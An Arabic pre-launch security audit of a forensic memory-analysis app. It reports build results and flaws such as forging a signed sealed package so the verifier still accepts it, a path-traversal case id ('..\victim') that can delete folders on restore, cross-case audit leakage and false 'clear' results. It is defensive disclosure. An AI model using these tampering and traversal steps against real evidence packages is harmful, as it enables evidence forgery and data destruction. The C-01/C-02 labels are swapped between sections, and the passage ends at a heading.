# تدقيق جاهزية إطلاق VEXORA (Forensic Intelligence Studio)

**تاريخ التدقيق:** 2026-12-15  
**المشروع:** D:/adce626/forensic-studio — إصدار package.json / Cargo.toml 2.1.1، git HEAD 39751c5  
**نوع التدقيق:** مراجعة كود أمنية و DFIR وتشغيلية قبل الإطلاق الرسمي.  
**قيود ملزمة:** لم يُعدَّل أي كود أو ملف في المشروع؛ الملف الوحيد الذي أُنشئ هو هذا الملف LAUNCH_AUDIT.md. لم تُرفع أي صورة ذاكرة أو بيانات منها إلى أي خدمة خارجية. الملفات المؤقتة المستخدمة لإثبات الثغرات أُنشئت خارج المشروع تحت C:/Users/msi/AppData/Local/Temp/opencode/vexaudit. لا توجد صور ذاكرة (raw / mem / vmem / dmp / img / aff4 / lime) داخل المشروع أو في بيئة التدقيق.

**وسوم الأدلة المستخدمة في كل عيب:**
- **[مؤكد بالتنفيذ]**: شوهد السلوك أو النتيجة فعليًا بأمر أو أداة أو حزمة اختبار.
- **[مستنتج من الكود]**: ثابت من قراءة الكود ومسار التنفيذ، لكن لم يُشغَّل سيناريو الهجوم/الخطأ كاملًا (مثلًا يحتاج GUI أو صورة ذاكرة أو صلاحيات نظام).
- **[يحتاج تحقق]**: فرضية أو أثر يعتمد على بيئة تشغيل لم تتوفر أثناء التدقيق.

**ملاحظة عن الملفات الموجودة مسبقًا:** توجد في جذر المشروع ملفات غير متتبعة في git: ANALYSIS.md و BUGS.md و IMPROVEMENTS.md و ROADMAP.md. لم يُعتمد عليها كمرجع ولم تُعدَّل؛ كل ما في هذا التقرير مبني على قراءة الكود ونتائج الأوامر أدناه. بعض ما ورد في BUGS.md قديم أو غير مطابق للحالة الحالية للكود.

---

## 1. الملخص التنفيذي

### الحكم
**VEXORA غير جاهز للإطلاق الرسمي (Not Ready) ولا يُنصح باستخدامه حاليًا على قضايا حقيقية أو لتسليم أدلة إلى جهة خارجية.**

المشروع طموح ومتماسك معماريًا، وفيه أساس جيد: واجهة عربية/إنجليزية، محرك Volatility 3 مضمّن، قاعدة SQLite، تقارير، وفكرة حزمة تحقق مستقلة. لكن نتائج التدقيق تُظهر أن **الضمانات الأمنية والجنائية الأساسية التي يتسوّق بها المنتج (sealed package، audit chain، engine integrity، sealed case) إما قابلة للتحايل أو غير مكتملة**، وأن نتائج بعض الفحوصات قد تبدو "نظيفة" رغم أن بياناتها لم تُحلَّل أصلًا. أضف إلى ذلك أن **بوابة CI كما هي في المستودع ستفشل** بسبب cargo fmt، وأن التحديث التلقائي معطّل فعليًا بسبب صلاحيات Tauri، وأن التوقيع والتحديث والتثبيت على جهاز نظيف لم تُختبر بعد كما تعترف docs/LAUNCH.md نفسها.

### أخطر 5 مشاكل
1. **[C-02 — حرِج، مؤكد بالتنفيذ] تزوير حزمة مختومة مقبولة من المتحقق:** يمكن تغيير صورة القضية وبيانات المحلل وملخص النتائج وملفات التقارير في حزمة موقّعة، ثم إعادة حساب hashes غير الموقّعة، فيقول vexora-verify إن الحزمة سليمة والتوقيع والختم صحيحان. التوقيع لا يغطي صورة القضية ولا محتوى التقارير ولا case.json/results.json.
2. **[C-01 — حرِج، قبول الحزمة مؤكد بالتنفيذ والحذف مستنتج من الكود] path traversal وحذف مجلد عشوائي عند restore_package:** حزمة غير مختومة تحمل case id مثل ..\victim تجتاز المتحقق، ثم يستخدم restore_package هذا المعرّف دون تعقيم لبناء المسار واستدعاء remove_dir_all على مجلد موجود.
3. **[H-01 + H-02 — عالي] "sealed" ليس مختومًا فعلًا، وتصدير الحزمة يسرّب سجل قضايا أخرى:** dump_files و audit_note يعدّلان قضية مختومة دون فحص الإغلاق، وpackage() يضم كل صفوف audit لكل القضايا في قاعدة البيانات إلى الحزمة المصدَّرة.
4. **[H-03 + H-04 — عالي] نتائج "clear" كاذبة وبيانات plugins محذوفة بصمت:** أسئلة التحقيق Q2/Q3 تجيب "لا توجد عمليات مخفية / لا توجد وحدات غير مرتبطة" بعد تشغيل psxview/ldrmodules بنجاح رغم أن run_scan لا يحلّل outputs هذين الـ pluginين أصلًا. وعشرات الـ plugins المدرجة في allow-list (psscan، svcscan، handles، psxview، ldrmodules، userassist، scheduled_tasks، filescan، timeliner وغيرها) تُسجَّل ok دون أي typed rows.
5. **[H-05 + H-06 + H-09 — عالي] سلامة الأدلة قابلة للكسر:** hash الصورة عند إنشاء القضية يأتي من الواجهة ولا يعيد الـ backend حسابه؛ hash أثناء الحساب يفحص تغيّر الحجم فقط؛ أوامر kill/cancel قد تترك محرك Volatility يعمل أو تنتظر للأبد؛ وسجل plugin_runs لا يحفظ argv/engine path/engine hash/symbols folder لكل تشغيل، خلافًا لما يوحي به README.

### أول 5 خطوات عملية (بهذا الترتيب)
1. **إعادة تصميم الختم والتحقق (Seal v2)** بحيث يوقّع مفتاح Ed25519 تمثيلًا قانونيًا (canonical) يغطي: caseId و sealedUtc و imageSha256 و case.json و results.json و audit chain head و قائمة التقارير مع hashes، ويرفض المتحقق أي حزمة مختومة بلا توقيع أو بأي حقل غير مطابق. أضف اختبار انحدار للحزمة المزوّرة التي نجحت في هذا التدقيق.
2. **إغلاق ثغرة restore_package:** ارفض أي case id لا يطابق ^[A-Za-z0-9_-]{1,64}$، وولّد معرّفًا جديدًا دائمًا عند الاستيراد بدل الثقة بمعرّف الحزمة، وامنع الخروج من مجلد cases عبر canonicalize، ولا تستدعِ remove_dir_all على مجلد لم يُنشئه التطبيق في هذه العملية. أضف اختبارات لـ ..\ و / و C:\ و ADS وأسماء الأجهزة المحجوزة.
3. **فرض الإغلاق مركزيًا:** انقل فحص ensure_open إلى طبقة قاعدة البيانات/الأوامر لكل ما يكتب (dump_files، audit_note، وحتى مسارات YARA والتفريغ)، وأعد تصميم سلسلة audit لتكون لكل قضية أو لتنقية تصدير الحزمة بحيث لا تظهر بيانات قضايا أخرى.
4. **إصلاح صدق النتائج:** إما تحليل typed rows لـ psxview/ldrmodules/psscan/banners/plugins الملفات، أو إزالتها من allow-list وملفات scan profiles، وتغيير أسئلة Q2/Q3 من "clear" إلى "unknown / not analyzed" عندما لا توجد بيانات محلَّلة. أعد تشغيل تقييم MITRE على الـ findings مع تصحيح القواعد.
5. **تجميد الإصدار حتى بوابة إطلاق خضراء:** إصلاح fmt/lint، تصفير تحذيرات cargo audit أو توثيقها، إصلاح صلاحيات التحديث أو تعطيل فحص البدء الصامت نهائيًا، إضافة اختبارات حقيقية على صورة Windows (مقارنة مع Volatility CLI)، ثم تنفيذ التوقيع Authenticode واختبار التثبيت/إلغاء التثبيت/التحديث على VM نظيف قبل أي beta خارجية.

---

## 2. فهم المشروع والبنية

### 2.1 المعمارية العامة
- **الواجهة:** React 19 + Vite 8 + TypeScript، داخل WebView عبر Tauri 2. الصفحات: MainPage (intake)، AnalysisPage (لوحة التحليل)، PluginsPage، ReportsPage، ComparePage، ArchivePage، FlagsPage، IocPage، QuestionsPage، SettingsPage، YaraPanel، GlobalSearch، RelationshipGraph، TitleBar، Nav. دعم عربي/إنجليزي و RTL/LTR عبر store.tsx و i18n.ts.
- **طبقة Tauri/Rust:** مكتبة forensic_studio_lib في src-tauri/src. lib.rs يسجّل 59 أمر Tauri، منها: image_meta، hash_image، probe_vol، engine_integrity، verify_image_hash، prepare_symbols، create_case، list_cases، get_case، run_info، run_scan، stop_scan، dump_files، analyze_persistence، yara_status/scan/scan_files/matches، ioc_search/export_csv، report export، audit_chain، seal_state/case/reopen، export_package، verify_package_cmd، restore_package_cmd، delete_case، وغيرها.
- **التخزين:** قاعدة SQLite واحدة في app_local_data_dir/forensic-studio.db (schema version 11) تضم القضايا، plugin_runs، info_rows، العمليات، الشبكة، الذاكرة، الأسئلة، findings، audit، seal وغيرها. مجلد عمل لكل قضية يحتوي raw و reports و dump و audit.log و package.
- **المحرك:** Volatility 3 Framework 2.28.2 مضمّن مع Python 3.12.10 وyara-x 1.25.0 وcapstone وpefile وpycryptodome. engine/manifest.json يصف 1408 ملفًا. التشغيل عبر engine/python/python.exe engine/vol.py بأوامر ثابتة البنية: -r jsonl -f image [--offline] [-s symbols] [--parallelism threads|processes] plugin extra...، دون shell.
- **التحقق من المحرك:** خيط خلفية يتحقق من ملفات المحرك مقابل manifest.json عند بدء التطبيق؛ run_plugin_full ينتظر نتيجة الفحص بحد أقصى 30 ثانية قبل أول تشغيل للمحرك المضمّن.
- **المكونات المساندة:** verify/ crate مستقل (vexora-verify) لفحص حزمة zip دون قاعدة بيانات أو شبكة؛ scripts/ لتحضير المحرك والبناء والتوقيع؛ legal/ للإشعارات والترخيص؛ .github/workflows/ci.yml و clean-build.yml.

### 2.2 حدود الثقة
- WebView يستطيع استدعاء أوامر التطبيق المسجلة في lib.rs. ملف capabilities/default.json يمنح فقط core:default وصلاحيات نافذة وdialog:default، أي لا يمنح updater أو process، لكنه لا يقيّد أوامر التطبيق المخصصة الـ 59 (بحسب إعداد Tauri هنا لا توجد permissions مخصصة للأوامر). لذلك أي XSS/اختراق للـ WebView يعني الوصول إلى كل الأوامر: قراءة ملفات محلية، كتابة CSV إلى مسارات، تشغيل dump، استيراد حزم، حذف قضايا... إلخ.
- لم نجد في src/ أي استخدام لـ dangerouslySetInnerHTML أو innerHTML أو eval أو new Function أو window.open. React يهرّب النصوص افتراضيًا، وHTML report يستخدم دالة esc. CSP في tauri.conf.json قوي نسبيًا: script-src 'self'، object-src 'none'، frame-src 'none'، base-uri 'self'، form-action 'none'، مع style-src 'unsafe-inline' وconnect-src 'self' ipc: http://ipc.localhost. لا يوجد shell plugin مسجل.
- مدخلات الذاكرة (أسماء عمليات، command lines، مسارات، سلاسل malfind، أسماء ملفات dump) تُعامل كبيانات غير موثوقة من ناحية العرض والتصدير. React يحمي العرض، لكن CSV export لا يحيّد صيغ الجداول (H-07)، وملفات dump قد تُكتب بأسماء من داخل الصورة (نتفادى الجزم بوجود traversal في Volatility DumpFiles نفسه، لكن المجلد المشترك لا يُنظَّف).

### 2.3 جدول الميزات والحالة
تعريف الحالة: **Works** = مسار التنفيذ موجود ومثبت باختبارات/كود دون عيب حاجب معروف (وقد لا يكون مُختبرًا على صورة حقيقية أثناء هذا التدقيق)؛ **Incomplete** = ناقص أوجزئي أو غير آمن؛ **Broken** = لا يؤدي وظيفته؛ **UI only** = واجهة بلا أثر خلفي (لم نجد حالة مؤكدة). النجمة * تعني: مثبت بالكود/الاختبارات الآلية لكن غير مُتحقق منه على صورة ذاكرة حقيقية في هذا التدقيق.

| الميزة | الحالة | ملاحظة موجزة |
|---|---|---|
| Intake + SHA-256 streaming + فتح read-only | Works* مع عيب H-06 | hash streaming ومعالجة 4MiB chunks واختبار digest ثابت؛ لكن create_case يثق بـ hash القادم من الواجهة، والفحص أثناء الحساب لا يكشف تغيّر المحتوى بنفس الحجم |
| إنشاء قضية ومجلد عمل | Works | case_dir قابل للتهيئة، acquisition_tool = VEXORA، audit يُسجَّل |
| كشف إصدار Volatility | Works | probe يستدعي -q -h ويطابق 2.28.2؛ بلا timeout |
| سلامة المحرك (Engine integrity) | Incomplete | manifest غير موقّع، الفحص مرة واحدة عند البدء، engine_id يهشّ vol.py فقط، المحرك الخارجي يتجاوز الفحص |
| الفحص الأساسي Windows: info/pslist/pstree/cmdline/netscan/netstat/malfind | Works* | typed parsers موجودة ومختبرة وحداتيًا؛ الاختبار التكاملي يستخدم fake_vol.exe لغير info |
| باقي plugins الـ allow-list (psxview، ldrmodules، psscan، svcscan، handles، userassist، scheduled_tasks، filescan، timeliner، banners، Linux/macOS) | Incomplete | تُشغَّل وتُسجَّل ok=true مع 0 typed rows؛ راجع H-03/H-04 |
| Scan profiles (Quick/Malware/Network/Full) | Incomplete | تعمل، لكن Malware/Full تضم plugins مهمَلة النتائج، ما يعطي إحساسًا بتغطية غير حقيقية |
| الإلغاء/المهلة/التوازي | Incomplete | kill مرة واحدة مع تجاهل الفشل، سباق إلغاء قبل spawn، ScanControl عالمي مشترك بين القضايا (H-05) |
| Symbols download والوضع offline | Works* | prepare_symbols موجود ويستخدم symbols dir؛ لم نختبر التنزيل ولا فحص offline حقيقيًا. المسار القديم %LOCALAPPDATA%/Forensic Studio/symbols (L-02) |
| الأسئلة السبعة Q1–Q7 | Broken جزئيًا | Q2/Q3 ترجعان clear بعد psxview/ldrmodules دون تحليل (H-03)؛ Q1/Q4–Q7 تعتمد على typed data وقد تتأثر بنقص الـ parsers |
| Injection lab | Incomplete | يعتمد على findings المستخرجة؛ قيمة psxview/ldrmodules لا تصل إلى typed findings |
| MITRE ATT&CK map | Incomplete | خريطة الواجهة تُبنى من persistence findings فقط؛ قواعد أخرى بها miss-mapping (M-05) |
| YARA (ذاكرة وملفات) | Works* / Incomplete | ذاكرة: yara_scan مع ensure_open؛ ملفات: temp predictable وبلا timeout (M-02) |
| Timeline | Works* | مبني على pstree/procs؛ لم يُختبر على صورة حقيقية |
| Global search / IOC search | Works* | بحث عربي/نصي؛ لم يُختبر على GUI أو صورة |
| EVTX import/linking | Works* | مربوطة بـ PIDs وتمييز PID reuse حسب README؛ لم نختبر ملف EVTX حقيقيًا |
| Compare cases / Archive | Works* | أوامر compare_cases وarchive موجودة؛ لم تُختبر واجهيًا |
| Notes / Audit notes | Works مع عيب H-01 | audit_note يكتب في قضية مختومة |
| التقارير: DOCX/PDF/JSON/STIX 2.1/MISP | Works* | HTML escaping جيد في المواضع المفحوصة؛ PDF يعتمد على Edge/Chrome headless محلي وقد يسقط إلى HTML؛ لم نختبر التوليد فعليًا |
| Seal / export package / verify / restore | **Broken** | C-01 وC-02 وH-01/H-02؛ المتحقق يقبل تزويرًا وحزمًا خبيثة |
| Audit chain / chain of custody | Incomplete | سلسلة SHA-256 غير مفتاحية وعالمية لكل القضايا، وقابلة لإعادة الحساب محليًا؛ seal لا يغطي كل شيء (M-04، C-02) |
| Enrichment (VirusTotal/MalwareBazaar/HashLookup) | Works* | يرسل hashes فقط، HTTPS، بمبادرة المستخدم وبمفاتيح محلية مشفرة DPAPI على Windows؛ لم نختبر الشبكة |
| API keys storage | Works* | DPAPI على Windows و0600 على غير Windows وتحويل legacy |
| التحديث التلقائي | **Broken** | أوامر updater/process غير مسموحة في capabilities؛ الفشل صامت (H-08) |
| Installers NSIS/MSI + portable + code signing | Incomplete | الإعدادات والسكربتات موجودة؛ لا شهادة Authenticode، ولا إثبات تحديث/تثبيت نظيف، ولا أثر بناء 2.1.1 حديث أثناء التدقيق |
| i18n / RTL | Incomplete | 584 مفتاحًا غير فارغة في ar/en وتطابق placeholders؛ لكن أقسامًا إنجليزية ثابتة (M-08) |
| Licensing / notices | Works مع مخاطر | LICENSE هو VSL 1.0 وليس رخصة permissive؛ الإشعارات والترخيص موجودة؛ انظر قسم التوزيع |
| Tests / CI | Incomplete / Broken gate | 172 اختبارًا ناجحًا، clippy نظيف، لكن fmt يفشل و9 lint warnings والـ CI سيفشل، والاختبارات لا تغطي الهجمات ولا صورة حقيقية |

---

## 3. نتائج أوامر البناء والفحص (مؤكدة بالتنفيذ)

**البيئة:** Windows PowerShell، Node v24.21.0، npm 11.19.0، cargo/rustc 1.100.1، cargo-audit 0.23.0. لا يوجد rg مثبت.

| الأمر | النتيجة | التفاصيل |
|---|---|---|
| npm test | **PASS** | 6 ملفات اختبار / 31 اختبار Vitest |
| npm run lint | PASS مع تحذيرات (9) | App.tsx:64 missing dep lang؛ TitleBar.tsx:7 fast-refresh export؛ YaraPanel.tsx:169 missing dep lang؛ caseStore.tsx:203 missing detectOsImage؛ caseStore.tsx:419 missing osDetection؛ caseStore.tsx:465 fast-refresh؛ store.tsx:34,41,137 fast-refresh. CI لا يستخدم --max-warnings 0 |
| npm run build | PASS مع تحذير | tsc --noEmit && vite build؛ الحزمة dist/assets/index-*.js بحجم 503.93 kB (>500 kB)، وتحذير dynamic import لـ @tauri-apps/api/window |
| npm audit | 0 vulnerabilities | 384 حزمة (11 prod، 374 dev، 88 optional) |
| cargo clippy --all-targets -- -D warnings | **PASS** | صفر تحذيرات |
| cargo test (src-tauri) | **PASS** | 129 lib + 12 integration = 141 اختبار Rust: b1_info_not_stored (2)، leads_benchmark (3)، os_family_null_effect (1)، package_verify (2)، phase3 (3، وwindows_info_end_to_end يُتخطى دون FS_TEST_IMAGE)، run_scan_info_derives_os (1). المجموع مع Vitest = 172 وليس 174 كما في README |
| cargo audit | exit 0 مع تحذيرات | 520 crate: RUSTSEC-2026-0543 chrono 0.4.45 unmaintained؛ RUSTSEC-2024-0370 proc-macro-error 1.0.4 unmaintained؛ RUSTSEC-2024-0429 glib 0.18.5 unsound (upgrade >=0.20؛ غالبًا تبعية Linux)؛ crates yanked: pin-project-lite 0.2.18، serde/serde_core/serde_derive 1.0.229، sha2 0.11.2 |
| cargo fmt --all -- --check (src-tauri) | **FAIL (exit 1)** | فروق في build.rs:69,88؛ case.rs:114,1036,1499؛ tests/b1_info_not_stored.rs؛ tests/os_family_null_effect.rs؛ tests/run_scan_info_derives_os.rs. كلا الـ workflows (ci.yml و clean-build.yml) يشغّل cargo fmt --check، فالـ CI كما هو في المستودع سيفشل |
| engine smoke | PASS | engine/python/python.exe engine/vol.py -q -h يطبع Volatility 3 Framework 2.28.2؛ manifest: 1408 ملفًا، volatility3==2.28.2، yara-x==1.25.0، pycryptodome==4.7.0، capstone==5.0.6، pefile==2024.8.26، Python 3.12.10 |
| صورة ذاكرة حقيقية | غير متاح | لا توجد أي صورة في المشروع؛ اختبار windows_info_end_to_end يتخطى دون FS_TEST_IMAGE؛ لا يمكن مقارنة مخرجات التطبيق مع Volatility CLI على نفس الصورة ضمن هذا التدقيق |

---

## 4. سجل العيوب المفصّل

### 4.1 حرِج (Critical)

#### C-01 — تزوير حزمة مختومة وموقّعة يجتاز vexora-verify
- **الخطورة:** Critical | **الحالة:** [مؤكد بالتنفيذ] (توليد حزم اختبار في مجلد مؤقت وتشغيل vexora-verify.exe)
- **الموقع:** src-tauri/src/seal.rs:106-122 (seal_hash يشمل image_sha بينما seal_preimage لا يشمله)، seal.rs:187-250 (seal يوقّع preimage فقط)، seal.rs:673-760 (فحص الختم والتوقيع الاختياري؛ (None, None) تُقبل كتوقيع صحيح)، seal.rs:776-945 (verify_package_bytes)، verify/src/main.rs:301-355 (نفس الفحص في الأداة المستقلة).
- **كيف يحدث:** أُنشئت حزمة sealed-orig.zip موقّعة بمفتاح Ed25519. ثم عُدّل case.json (تحويل image sha256 من aaaa... إلى bbbb...، analyst من alice إلى mallory، وعدّادات results)، وعُدّل manifest.image.sha256، وأُعيد حساب sealHash في seal.json وmanifest.json، وأُعيد حساب hashes ملفات manifest. أُبقيت signature/publicKey/caseId/sealedUtc/chainHead/reportsJson الأصلية. النتيجة: vexora-verify sealed-tampered.zip --json أعاد ok:true وexit 0، مع نجاح فحوص signature وseal وimage. كما أن seal.json بلا signature أو publicKey يُقبل كـ غير موقّع.
- **الأثر:** أي طرف يستطيع تعديل الحزمة (أو مهاجم يريد تزوير دليل) يمكنه تغيير صورة القضية وبيانات المحلل وملخص النتائج وملفات التقارير بينما تؤكد الأداة المستقلة أن الحزمة "سليمة وموثوقة". هذا يهدم الغرض الأساسي من sealed package وvexora-verify. التوقيع لا يربط كذلك صورة القضية بالختم (seal_hash غير مغطى بالتوقيع).
- **الإصلاح:** إصدار Seal v2 مع domain separation: وقّع تمثيلًا قانونيًا (canonical JSON) يغطي version وcaseId وsealedUtc وchainHead وimageSha256 وhash(case.json) وhash(results.json) وhashes ملفات التقارير وreportsJson واسم الأداة/إصدارها. اجعل التوقيع إلزاميًا للحزمة المختومة (أو حالة unsealed صريحة منفصلة تُرفض افتراضيًا). على المتحقق إعادة حساب كل هذه الحقول من ملفات الحزمة ومقارنتها بالتوقيع؛ احفظ نسخة schema/version وارفض الحزم القديمة افتراضيًا. أضف اختبارات: تعديل byte في case.json، results.json، تقرير، صورة القضية، أو إسقاط التوقيع يجب أن يفشل. لا تعتمد على manifest غير موقّع لقراءة any field حساس.

#### C-02 — Path traversal وحذف/كتابة مجلدات عبر case id في حزمة غير مختومة عند الاستعادة
- **الخطورة:** Critical | **الحالة:** قبول الحزمة الخبيثة من المتحقق [مؤكد بالتنفيذ]؛ الحذف/الكتابة عبر restore_package [مستنتج من الكود] (تعذّر تشغيل استدعاء restore داخل بيئة التدقيق بسبب فشل تشغيل binary خارجي بـ 0xc0000139)
- **الموقع:** src-tauri/src/seal.rs:970-1090 (قراءة case.json؛ base_id = record.id ثم new_id = base_id؛ case_dir = root.join(&new_id) في ~1006؛ remove_dir_all(&case_dir) في ~1014-1016؛ كتابة الملفات المستخرجة تحت نفس المسار؛ db::insert_case)، src-tauri/src/seal.rs:915-939 (مطابقة case id مع seal تجري فقط إذا كانت الحزمة sealed)، src-tauri/src/db.rs:827-851 (insert_case لا يعقّم المعرّف)، src-tauri/src/case.rs:3219-3235 (restore_package_cmd مكشوف للواجهة).
- **كيف يحدث:** صُنعت حزمة traversal.zip غير مختومة، case.json فيها id = ..\victim، مع audit chain وmanifest صحيحين. المتحقق vexora-verify أعاد ok:true وexit 0 لأن فحص أسماء مدخلات zip آمن، لكنه لا يفحص صلاحية case.json.id حين تكون الحزمة غير مختومة. عند استدعاء restore_package: يُقرأ record.id كما هو، يُختار new_id = ..\victim (أو مسار مطلق/ADS/أي شيء آخر)، يُبنى case_dir = cases_dir.join(new_id) فيخرج خارج مجلد القضايا؛ وإذا وُجد المجلد يُنفَّذ remove_dir_all عليه قبل إنشاء الملفات. آمن safe_relative_path يطبق على أسماء مدخلات zip فقط لا على case id.
- **الأثر:** مهاجم يرسل حزمة قضية لزميل يحاول استيرادها يمكنه حذف أي مجلد يستطيع مستخدم VEXORA حذفه (مجلدات المستخدم، قضايا أخرى، مجلدات مشتركة) أو الكتابة في مسارات خارج cases. هذا ضرر مباشر على سلامة الأدلة والجهاز. كما أن db.insert_case يخزن المعرّف الخبيث.
- **الإصلاح:** لا تثق أبدًا بـ id القادم من الحزمة. عند الاستيراد ولّد id جديدًا دائمًا (UUID/طابع زمني مع فحص التصادم) واعتبر id القديم metadata فقط. إن لزم قبول id، افرض regex صارمًا ^[A-Za-z0-9_-]{1,64}$ وارفض أي / \ : .. أو مسار مطلق أو أسماء أجهزة محجوزة. بعد بناء case_dir تأكد canonicalize أنه داخل cases_root. لا تستدعِ remove_dir_all على مجلد غير منشأ داخل عملية الاستيراد نفسها؛ استخدم إنشاء مجلد جديد حصريًا (create_new / temp dir ثم rename). أضف اختبارات رفض لـ ..\ و..\..\ وC:\Windows وa/b وa:b وحزم sealed/unsealed.

### 4.2 عالي (High)

#### H-01 — القضية المختومة قابلة للتعديل عبر dump_files وaudit_note
- **الخطورة:** High | **الحالة:** [مستنتج من الكود]
- **الموقع:** src-tauri/src/dump.rs:41-224 (يستدعي db::get_case فقط في السطر 52 ولا يستدعي ensure_open؛ يكتب ملفات في <case>/dump، ثم db::insert_run وdb::replace_file_hashes وdb::audit في ~120-190)؛ src-tauri/src/case.rs:1840-1853 (audit_note يضيف صف audit دون get_case أو ensure_open)؛ فحص ensure_open غير موجود كذلك في مساري YARA للملفات (yara.rs:289) وبعض أوامر أخرى؛ المرجع db.rs:1591-1607.
- **كيف يحدث:** بعد seal_state(case)، تستدعي الواجهة (أو أي XSS) dump_files على نفس القضية فينجح: يستخرج ملفات جديدة، يستبدل file_hashes، يضيف plugin_runs وaudit، ويغيّر audit chain head. audit_note يسمح أيضًا بإضافة أي action/detail لقضية مختومة أو حتى قضية غير موجودة. تغيير حالة القضية أو بياناتها بعد الختم يبطل معنى "sealed" وقد يجعلها غير قابلة للتحقق أو يضيف أدلة بعد الختم.
- **الأثر:** نفي "sealed means sealed"؛ يمكن إدخال أدلة/سجلات بعد الختم أو تخريب file hashes، كما أن dump_files يبقي آثارًا في audit.log/DB بعد الختم؛ بذلك تصبح ضمانة sealed/frozen غير موثوقة غير موثوق.
- **الإصلاح:** فرض فحص الحالة المختومة مركزيًا في طبقة DB (مثلًا trigger/guard داخل دوال الكتابة كلها) وليس في كل command يدويًا؛ رفض كل كتابة أو audit أو dump أو فحص ملفات/تفريغ لقضية sealed مع خطأ صريح. اجعل audit_note يتحقق من وجود القضية وحالتها. أضف اختبارات تكاملية لكل أوامر الكتابة على قضية مختومة.

#### H-02 — تصدير الحزمة يضم سجل audit لجميع القضايا (تسريب بيانات)
- **الخطورة:** High | **الحالة:** [مستنتج من الكود]
- **الموقع:** src-tauri/src/seal.rs:293-446 (الاستدعاء db::audit_chain_rows(conn) في ~303 دون تمرير case_id)، src-tauri/src/db.rs:1472-1495 (SELECT ... FROM audit ORDER BY id ASC دون WHERE)، src-tauri/src/db.rs:1497-1538 (السلسلة عالمية واحدة لكل القضايا).
- **كيف يحدث:** عند export_package لقضية A، تُجمع كل صفوف audit في قاعدة البيانات (بما فيها قضايا B وC) وتُكتب في audit.json داخل الحزمة. لأن السلسلة عالمية، لا يمكن ترشيح صفوف A وحدها دون كسر التحقق الحالي.
- **الأثر:** تسريب معلومات حساسة عند مشاركة حزمة قضية مع جهة خارجية: أسماء/مسارات قضايا أخرى، أسماء صور وhashes، أوقات العمل، أسماء محللين، تفاصيل plugins وأخطاء. هذا انتهاك سرية وخصوصية وقد يخالف متطلبات القضايا.
- **الإصلاح:** إعادة تصميم السلسلة لتكون لكل قضية (مع سلسلة نظام منفصلة للتدقيق العام)، أو على الأقل إنشاء سلسلة فرعية قابلة للتحقق للقضية وتضمينها فقط. لا تُصدَّر تفاصيل قضايا أخرى مطلقًا؛ إن لزم إثبات الاتصال بالسلسلة العامة فاستخدم commitments/Merkle proofs لصفوف القضية فقط. أضف اختبارًا ينشئ قضيتين ويتأكد أن audit.json لقضية A لا يحتوي أي سلسلة/معرّف/تفصيل يخص B.

#### H-03 — أسئلة "clear" كاذبة لـ psxview/ldrmodules رغم عدم تحليل نتائجهما
- **الخطورة:** High | **الحالة:** [مستنتج من الكود]
- **الموقع:** src-tauri/src/questions.rs:87 (ran تعتمد فقط على r.ok)، questions.rs:192-200 (Q2 hidden processes: إذا ran psxview ترجع status "clear")، questions.rs:232-240 (Q3 unlinked modules: إذا ran ldrmodules ترجع status "clear")؛ src-tauri/src/case.rs:1345-1510 (لا يوجد arm لتحليل windows.malware.psxview.PsXView أو windows.malware.ldrmodules.LdrModules، فيُسجَّل run ok=true بـ rows=0).
- **كيف يحدث:** عند تشغيل scan profile Malware أو Full يُشغَّل psxview وldrmodules بنجاح (exit 0)، فيُحفظ run كـ ok=true، لكن run_scan_blocking لا يحلل stdout إلى typed findings لأن match على plugin id لا يشملهما. عند فتح Questions، ran() ترى run ناجحًا فتجيب "لا توجد عمليات مخفية" و"لا توجد وحدات غير مرتبطة" (clear) بدل unknown. وبالمثل Q2/Q3 قد تستخدمان findings فارغة أصلًا.
- **الأثر:** نتيجة "نظيف" مضللة لمحقق أو محكمة: قد تستبعد وجود عمليات مخفية/unlinked modules مع أن الأداة لم تحلل البيانات أصلًا. هذا أخطر من رسالة خطأ لأنه يخلق ثقة زائفة. يتعارض مباشرة مع طلبك: "هل الفشل يبدو كـ no threat؟" — نعم هنا.
- **الإصلاح:** لا تستخدم نجاح التشغيل كدليل اكتمال التحليل. اربط clear بوجود typed rows/تحليل فعلي (وجود نتائج psxview/ldrmodules محفوظة في جدول findings أو جدول مخصص مع حالة "analyzed/empty" موثقة). إن لم تُحلَّل، اجعل الحالة unknown/not-analyzed واذكر السبب. الأفضل: أضف parsers لـ psxview/ldrmodules واستخدمها فعليًا. أضف اختبارات: psxview/ldrmodules مع outputs فارغة/غير محللة لا يعطيان clear؛ outputs حقيقية تُنتج findings وتُغيّر الإجابة.

#### H-04 — Allow-list يشمل plugins لا يُحلَّل outputs لها وتُسجَّل كنجاح صامت
- **الخطورة:** High | **الحالة:** [مستنتج من الكود] (مع تأكيد وجود 34 plugin في allow-list مقابل 33 في src/data/plugins.ts بفحص الكود)
- **الموقع:** src-tauri/src/case.rs:1345-1510 (match arms فقط لـ windows.pstree/pslist/linux.pslist/mac.pslist/windows.cmdline/windows.netscan|netstat/linux.sockstat/mac.netstat/أي malfind/windows.info؛ لا شيء لـ windows.psscan، svcscan، handles، psxview، ldrmodules، userassist، scheduled_tasks، filescan، timeliner، banners، linux.pstree، linux.bash، linux.lsof، linux.lsmod، mac.pstree، mac.bash، mac.list_files، mac.lsmod)؛ src/data/plugins.ts (قائمة الواجهة 33 plugin، ملفات التعريف Windows-only وتضم psscan/psxview/ldrmodules/svcscan/handles/filescan/userassist/scheduled_tasks/timeliner)؛ README.md:79 (يعلن 34 allow-listed plugins).
- **كيف يحدث:** يختار المستخدم Malware profile فيُشغَّل psscan وpsxview وldrmodules؛ الخام يُكتب في raw وتُسجَّل rows=0 ok=true، فلا تظهر عمليات psscan (المخفية/المخترقة) ولا خدمات svcscan ولا handles ولا scheduled tasks ولا userassist في التحليل أو التقارير. الـ UI يُظهر أن التشغيل نجح. وبعض الـ workflows (Full profile) تشغّل 9 plugins بهذه الحالة.
- **الأثر:** فقدان بيانات جنائية مهمة مع انطباع كاذب بالتغطية الكاملة؛ التقارير تبدو "clean" لأن لا typed findings. كما أن Linux/macOS plugins في allow-list بلا parsers (معظمها) رغم أن الواجهة/README قد توحي بدعمها.
- **الإصلاح:** إما تنفيذ parsers وtyped storage لكل plugin في القائمة (على مراحل مع اختبارات على fixtures حقيقية)، أو تقليص allow-list وprofiles والواجهة إلى ما يُحلَّل فعلًا مع وسم واضح "raw only" للـ plugins التي تُستخرج دون تحليل. لا تُسجَّل runs كـ ok ذات قيمة تحليلية إن كانت rows=0 دون تفسير. حدّث README وعدد الـ plugins.

#### H-05 — عيوب الإلغاء والمهلة والتشغيل المتوازي: عمليات يتيمة أو انتظار غير منتهٍ
